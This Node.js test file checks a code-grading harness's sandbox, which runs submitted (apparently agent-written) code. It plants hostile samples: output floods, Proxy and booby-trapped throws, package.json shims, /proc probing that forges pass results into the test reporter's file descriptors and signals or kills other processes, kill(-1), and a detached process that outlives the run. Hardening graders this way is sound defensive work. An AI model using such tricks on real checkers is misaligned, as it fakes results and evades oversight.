  const big = await verdictOf('export const add = () => "x".repeat(4 << 20);\n');
  assert.equal(big.verdict, "fail", big.detail);
  const flood = await verdictOf(`import fs from "node:fs";\nconst junk = Buffer.alloc(1 << 20, 7);\ntry { for (let i = 0; i < 32; i++) fs.writeSync(3, junk); } catch {}\n${IMPL}`);
  assert.equal(flood.verdict, "fail", flood.detail);
});

test("E A9: 50 MiB of stdout/stderr noise from the module under test is ignored (honest add still passes)", async () => {
  const noise = `import fs from "node:fs";\nconst junk = Buffer.alloc(1 << 20, 65);\nfor (let i = 0; i < 50; i++) { try { fs.writeSync(1, junk); fs.writeSync(2, junk); } catch {} }\nexport const add = (a, b) => a + b;\n`;
  const r = await verdictOf(noise);
  assert.equal(r.verdict, "pass", r.detail);
});

test("E A10: a Proxy result or Proxy export is unsupported, never a value", async () => {
  const prox = "new Proxy({}, { get: () => 5, ownKeys: () => ['a'], getOwnPropertyDescriptor: () => ({ value: 5, enumerable: true, configurable: true }) })";
  const s1 = `${SUITE}import { add } from "./impl.mjs";\ntest("p", () => assert.deepEqual(add(), { a: 5 }));\n`;
  const r1 = await verdictOf(`export const add = () => ${prox};\n`, s1);
  assert.equal(r1.verdict, "fail", r1.detail);
  assert.equal(r1.errorCode, "CODE_REGRESSION");
  const s2 = `${SUITE}import { p } from "./impl.mjs";\ntest("p", () => assert.deepEqual(p, { a: 5 }));\n`;
  const r2 = await verdictOf(`export const p = ${prox};\n`, s2);
  assert.equal(r2.verdict, "fail", r2.detail);
});

test("E A11: throwing weird values fails without crashing; a test that expects a throw still passes", async () => {
  const s = `${SUITE}import { add } from "./impl.mjs";\ntest("x", () => assert.equal(add(1, 2), 3));\n`;
  for (const body of ["throw { toString() { throw 1; } }", "throw Object.defineProperty(new Error('x'), 'message', { get() { throw 1; } })"]) {
    const r = await verdictOf(`export const add = () => { ${body} };\n`, s);
    assert.equal(r.verdict, "fail", r.detail);
  }
  const st = `${SUITE}import { add } from "./impl.mjs";\ntest("t", () => assert.throws(() => add()));\n`;
  const r = await verdictOf("export const add = () => { throw { toString() { throw 1; } }; };\n", st);
  assert.equal(r.verdict, "pass", r.detail);
});

test("E A12: an agent package.json (type/imports) and node_modules shim do not change the verdict", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), IMPL);
    fs.writeFileSync(path.join(dir, "good.mjs"), "export const add = (a, b) => a + b;\n");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), ADD_SUITE);
    fs.writeFileSync(path.join(dir, "package.json"), '{"type":"commonjs","imports":{"#x":"./good.mjs"}}');
    fs.mkdirSync(path.join(dir, "node_modules", "node-test-shim"), { recursive: true });
    fs.writeFileSync(path.join(dir, "node_modules", "node-test-shim", "index.js"), "module.exports = {};");
    const r = await runPinned(dir, pinned(ADD_SUITE));
    assert.equal(r.verdict, "fail", r.detail);
  });
});

test("E H4: code.tests dev run reports the same-uid limitation; deferCodeTests runs nothing", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), "export const add = (a, b) => a + b;\n");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), GOOD_SUITE);
    const ran = await runStrict({ template: pinned(), snapshotDir: dir, requiredCheckIds: ["code.tests"] });
    assert.equal(ran.results[0].verdict, "pass", ran.results[0].detail);
    assert.ok(ran.limitations.some((l) => l.startsWith("code-tests-same-uid")), JSON.stringify(ran.limitations));
    const marker = path.join(dir, "marker.txt");
    fs.writeFileSync(path.join(dir, "impl.mjs"), `import fs from "node:fs";\nfs.writeFileSync(${JSON.stringify(marker)}, "ran");\nexport const add = (a, b) => a + b;\n`);
    const def = await runStrict({ template: pinned(), snapshotDir: dir, requiredCheckIds: ["code.tests"], deferCodeTests: true });
    assert.equal(def.results[0].verdict, "unavailable");
    assert.equal(fs.existsSync(marker), false);
  });
});

const WS_SHAPES_TEST = `import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
import { addAsync, rejectAsync, inc, mk, boom, PI } from './lib.mjs';
import dflt from './dflt.mjs';
import obj from './obj.mjs';
import data from './fixtures/d.json' with { type: 'json' };
const require = createRequire(import.meta.url);
test('async', async () => { assert.equal(await addAsync(1, 2), 3); await assert.rejects(rejectAsync(), { name: 'TypeError', message: 'nope' }); });
test('default fn + value + default object', () => { assert.equal(dflt(2, 3), 5); assert.equal(PI, 3.14); assert.equal(obj.add(1, 2), 3); });
test('cjs shapes', () => { assert.equal(require('./c1.cjs').add(1, 2), 3); assert.equal(require('./c2.cjs')(2, 3), 6); });
test('thrown error keeps name and code', () => { assert.throws(() => boom(), { name: 'RangeError', code: 'E_BOOM' }); });
test('state across calls', () => { assert.equal(inc(), 1); assert.equal(inc(), 2); });
test('values', () => {
  const m = mk();
  assert.deepStrictEqual(m.map, new Map([[1, 2]])); assert.deepStrictEqual(m.set, new Set([1])); assert.equal(m.big, 10n);
  assert.deepStrictEqual(m.date, new Date(0)); assert.equal(m.u, undefined); assert.ok(Number.isNaN(m.nan)); assert.ok(Object.is(m.neg0, -0));
});
test('json import and tmp writes', () => { assert.equal(data.k, 7); fs.writeFileSync(path.join(os.tmpdir(), 'x.txt'), 'y'); assert.equal(fs.readFileSync(path.join(os.tmpdir(), 'x.txt'), 'utf8'), 'y'); });
`;

test("E H5: honest module shapes (async, default, value, objects, cjs, errors, state, rich values, json, tmp) pass in code.tests_workspace", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/shapes.test.mjs", WS_SHAPES_TEST);
    put(dir, "in/fixtures/d.json", '{"k":7}');
    put(dir, "lib.mjs", `let n = 0;
export const addAsync = async (a, b) => a + b;
export const rejectAsync = async () => { throw new TypeError('nope'); };
export const inc = () => ++n;
export const mk = () => ({ map: new Map([[1, 2]]), set: new Set([1]), big: 10n, date: new Date(0), u: undefined, nan: NaN, neg0: -0 });
export const boom = () => { throw Object.assign(new RangeError('boom'), { code: 'E_BOOM' }); };
export const PI = 3.14;
`);
    put(dir, "dflt.mjs", "export default (a, b) => a + b;\n");
    put(dir, "obj.mjs", "const add = (a, b) => a + b;\nexport default { add };\n");
    put(dir, "c1.cjs", "function add(a, b) { return a + b; }\nmodule.exports = { add };\n");
    put(dir, "c2.cjs", "module.exports = function (a, b) { return a * b; };\n");
    const r = await one(dir, "code.tests_workspace", { minTests: 7 });
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("E H6: unsupported shapes (class, callback, object with methods, in-place mutation, child_process) fail (CODE_REGRESSION) in code.tests_workspace even when the assertions pass", async () => {
  const cases = {
    class: ["export class Stack {}\n", "import { Stack } from './lib.mjs';\ntest('s', () => { assert.ok(new Stack()); });\n"],
    callback: ["export const map = (a, f) => a.map(f);\n", "import { map } from './lib.mjs';\ntest('m', () => assert.deepEqual(map([1, 2], (x) => x * 2), [2, 4]));\n"],
    "object with methods": ["export const mk = () => ({ a: 1, f() { return 1; } });\n", "import { mk } from './lib.mjs';\ntest('o', () => assert.equal(mk().f(), 1));\n"],
    "in-place mutation": ["export const sortInPlace = (a) => { a.sort(); };\n", "import { sortInPlace } from './lib.mjs';\ntest('s', () => { const a = [3, 1, 2]; sortInPlace(a); assert.deepEqual(a, [1, 2, 3]); });\n"],
    "child_process": ["export const x = 1;\n", "import { execFileSync } from 'node:child_process';\nimport './lib.mjs';\ntest('c', () => { execFileSync(process.execPath, ['-e', '0']); });\n"],
  };
  for (const [label, [lib, body]] of Object.entries(cases)) {
    await withTempDir(async (dir) => {
      put(dir, "in/u.test.mjs", `${SUITE}${body}`);
      put(dir, "lib.mjs", lib);
      const r = await one(dir, "code.tests_workspace");
      assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
      assert.equal(r.errorCode, "CODE_REGRESSION");
      assert.match(r.detail, /cannot carry/, label);
    });
  }
});

test("E C1: proxy-fidelity false passes fail; an unused unsupported export taints nothing", async () => {
  const hdr = "import test from 'node:test'; import assert from 'node:assert/strict';\n";
  const cases = {
    ctorThrows: ["export class Stack { pop() { return undefined; } }\n", hdr + "import { Stack } from './lib.mjs';\ntest('pop on empty throws', () => { assert.throws(() => new Stack().pop()); });\n", "fail"],
    purity: ["export const sorted = (a) => a.sort();\n", hdr + "import { sorted } from './lib.mjs';\ntest('pure', () => { const a = [3, 1, 2]; assert.deepEqual(sorted(a), [1, 2, 3]); assert.deepEqual(a, [3, 1, 2]); });\n", "fail"],
    unusedClassFail: ["export class Unused {}\nexport const add = (a, b) => a - b;\n", hdr + "import { add } from './lib.mjs';\ntest('add', () => { assert.equal(add(1, 2), 3); });\n", "fail"],
    unusedClassPass: ["export class Unused {}\nexport const add = (a, b) => a + b;\n", hdr + "import { add } from './lib.mjs';\ntest('add', () => { assert.equal(add(1, 2), 3); });\n", "pass"],
  };
  for (const [label, [lib, body, want]] of Object.entries(cases)) {
    await withTempDir(async (dir) => {
      put(dir, "in/u.test.mjs", body);
      put(dir, "lib.mjs", lib);
      const r = await one(dir, "code.tests_workspace");
      assert.equal(r.verdict, want, `${label}: ${r.detail}`);
    });
  }
});

test("E I1: chownTree chowns children first and the top directory last, and refuses links", async (t) => {
  await withTempDir(async (dir) => {
    put(dir, "a/b/f.txt", "x");
    put(dir, "g.txt", "y");
    const order = [];
    t.mock.method(fs, "lchownSync", (p) => { order.push(path.relative(dir, p).split(path.sep).join("/")); });
    CK.chownTree(dir, 1234);
    assert.equal(order.at(-1), "");
    assert.ok(order.indexOf("a/b/f.txt") < order.indexOf("a/b") && order.indexOf("a/b") < order.indexOf("a") && order.indexOf("a") < order.indexOf(""), order.join(","));
    try {
      fs.symlinkSync(dir, path.join(dir, "a", "ln"), "dir");
    } catch {
      return; // no symlink privilege on this host
    }
    assert.throws(() => CK.chownTree(dir, 1234), /link/);
  });
});

test("E I3: a throwing cleanup never replaces the verdict; a surviving uid (afterRun false) fails the check", async () => {
  const run = (afterRun) => withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), "export const add = (a, b) => a + b;\n");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), ADD_SUITE);
    return CK.runCodeCheck("code.tests", pinned(ADD_SUITE), dir, { afterRun });
  });
  const ok = await run(() => { throw new Error("cleanup boom"); });
  assert.equal(ok.verdict, "pass", ok.detail);
  const dirty = await run(() => false);
  assert.equal(dirty.verdict, "fail", dirty.detail);
  assert.equal(dirty.errorCode, "CODE_REGRESSION");
});

test("E H7: the same unsupported shape under a pinned code.tests is a fail that names it", async () => {
  const suite = `${SUITE}import { Stack } from "./impl.mjs";\ntest("s", () => { assert.ok(new Stack()); });\n`;
  const r = await verdictOf("export class Stack {}\n", suite, pinned(suite));
  assert.equal(r.verdict, "fail", r.detail);
  assert.equal(r.errorCode, "CODE_REGRESSION");
  assert.match(r.detail, /unsupported/);
});

// Root-only (checker image): the real uid separation + netns wrapper. Run: see sample-code/README.md "code.tests".
test("E root: with ACHL_REQUIRE_ROOT_ISO=1 the root-gated tests must run, not skip", { skip: process.env.ACHL_REQUIRE_ROOT_ISO !== "1" }, () => {
  assert.ok(ROOT_ISO, "ACHL_REQUIRE_ROOT_ISO=1 but not root in the checker image (uid 0 and /opt/checker/run-checks.mjs)");
});

const rootIso = async () => (await import("/opt/checker/run-checks.mjs")).codeIsolation(true);
const rootRun = async (impl, suite = ADD_SUITE) =>
  withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), impl);
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), suite);
    return CK.runCodeCheck("code.tests", pinned(suite), dir, await rootIso());
  });
// live processes only: a killed orphan we never reaped (the container's PID 1 is this test run) is a zombie, not a survivor
const procUids = (uid) => fs.readdirSync("/proc").filter((n) => /^\d+$/.test(n) && (() => { try { return fs.statSync(`/proc/${n}`).uid === uid && !/^\d+ \(.*\) Z /.test(fs.readFileSync(`/proc/${n}/stat`, "utf8")); } catch { return false; } })());

test("E A13 (root): the code host cannot reach the test host or the orchestrator through /proc, signals or ppid", { skip: !ROOT_ISO }, async () => {
  const probe = `import fs from "node:fs";\nexport const hits = [];\nexport const nprocs = fs.readdirSync("/proc").filter((n) => /^\\d+$/.test(n)).length;\ntry {\n  for (const pid of fs.readdirSync("/proc").filter((n) => /^\\d+$/.test(n))) {\n    let cmd = ""; try { cmd = fs.readFileSync("/proc/" + pid + "/cmdline", "utf8"); } catch { continue; }\n    if (!cmd.includes("--test-reporter")) continue;\n    for (const fd of [3, 4]) { try { fs.writeFileSync("/proc/" + pid + "/fd/" + fd, ${JSON.stringify(PASS_JSON)}); hits.push("fd" + fd); } catch {} }\n    try { fs.closeSync(fs.openSync("/proc/" + pid + "/mem", "r+")); hits.push("mem"); } catch {}\n    try { process.kill(Number(pid), "SIGSTOP"); hits.push("stop"); } catch {}\n    try { fs.writeFileSync("/proc/" + pid + "/cwd/pwn.txt", "x"); hits.push("cwd"); } catch {}\n  }\n} catch {}\nif (process.ppid > 0) { try { process.kill(process.ppid, "SIGKILL"); hits.push("ppid"); } catch {} } // ppid 0 = this is PID 1 of its own PID namespace\n`;
  const suite = `${SUITE}import { add, hits, nprocs } from "./impl.mjs";\ntest("adds", () => assert.equal(add(1, 2), 3));\ntest("no hits", () => assert.deepEqual(hits, []));\ntest("own pid namespace", () => assert.ok(nprocs <= 3, "sees " + nprocs + " processes"));\n`;
  const good = await rootRun(`${probe}export const add = (a, b) => a + b;\n`, suite);
  assert.equal(good.verdict, "pass", good.detail);
  const bad = await rootRun(`${probe}export const add = (a, b) => a - b;\n`, suite);
  assert.equal(bad.verdict, "fail", bad.detail);
});

test("E A14 (root): kill(-1) from the code host ends in a fail and the runner survives", { skip: !ROOT_ISO }, async () => {
  const r = await rootRun(`try { process.kill(-1, "SIGKILL"); } catch {}\n${IMPL}`);
  assert.equal(r.verdict, "fail", r.detail);
});

test("E A15 (root): a detached grandchild holding fd 3 neither delays the verdict nor outlives the run", { skip: !ROOT_ISO }, async () => {
  const t = Date.now();
  const r = await rootRun(`import { spawn } from "node:child_process";\ntry { spawn("/usr/bin/setsid", ["/bin/sh", "-c", "sleep 30"], { detached: true, stdio: ["ignore", "ignore", "ignore", 3] }).unref(); } catch {}\nexport const add = (a, b) => a + b;\n`);
  assert.equal(r.verdict, "pass", r.detail);
  assert.ok(Date.now() - t < RUN_MS, `${Date.now() - t} ms`);
  assert.deepEqual([...procUids(1002), ...procUids(1003)], []);
});
